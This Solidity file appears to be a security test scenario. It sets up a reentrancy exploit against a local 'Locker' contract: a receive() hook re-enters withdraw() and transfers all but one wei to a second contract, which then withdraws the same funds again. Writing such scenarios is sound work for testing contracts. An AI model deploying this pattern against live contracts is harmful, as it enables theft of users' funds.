// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Scenario} from "./Scenario.sol";
import {Locker} from "../src/Locker.sol";

/// Gives away all but one wei, which a check for "the whole balance" would miss.
contract AllButOne is Scenario {
    function exploit() internal override {
        Collector collector = new Collector(locker);
        Splitter splitter = new Splitter(locker, collector);
        splitter.run{value: 1 ether}();
        collector.collect();
    }
}

contract Splitter {
    Locker immutable locker;
    Collector immutable collector;

    constructor(Locker locker_, Collector collector_) {
        locker = locker_;
        collector = collector_;
    }

    function run() external payable {
        locker.deposit{value: msg.value}();
        locker.withdraw();
        payable(msg.sender).transfer(address(this).balance);
    }

    receive() external payable {
        locker.give(address(collector), locker.balanceOf(address(this)) - 1);
    }
}

contract Collector {
    Locker immutable locker;

    constructor(Locker locker_) {
        locker = locker_;
    }

    function collect() external {
        locker.withdraw();
        payable(msg.sender).transfer(address(this).balance);
    }

    receive() external payable {}
}
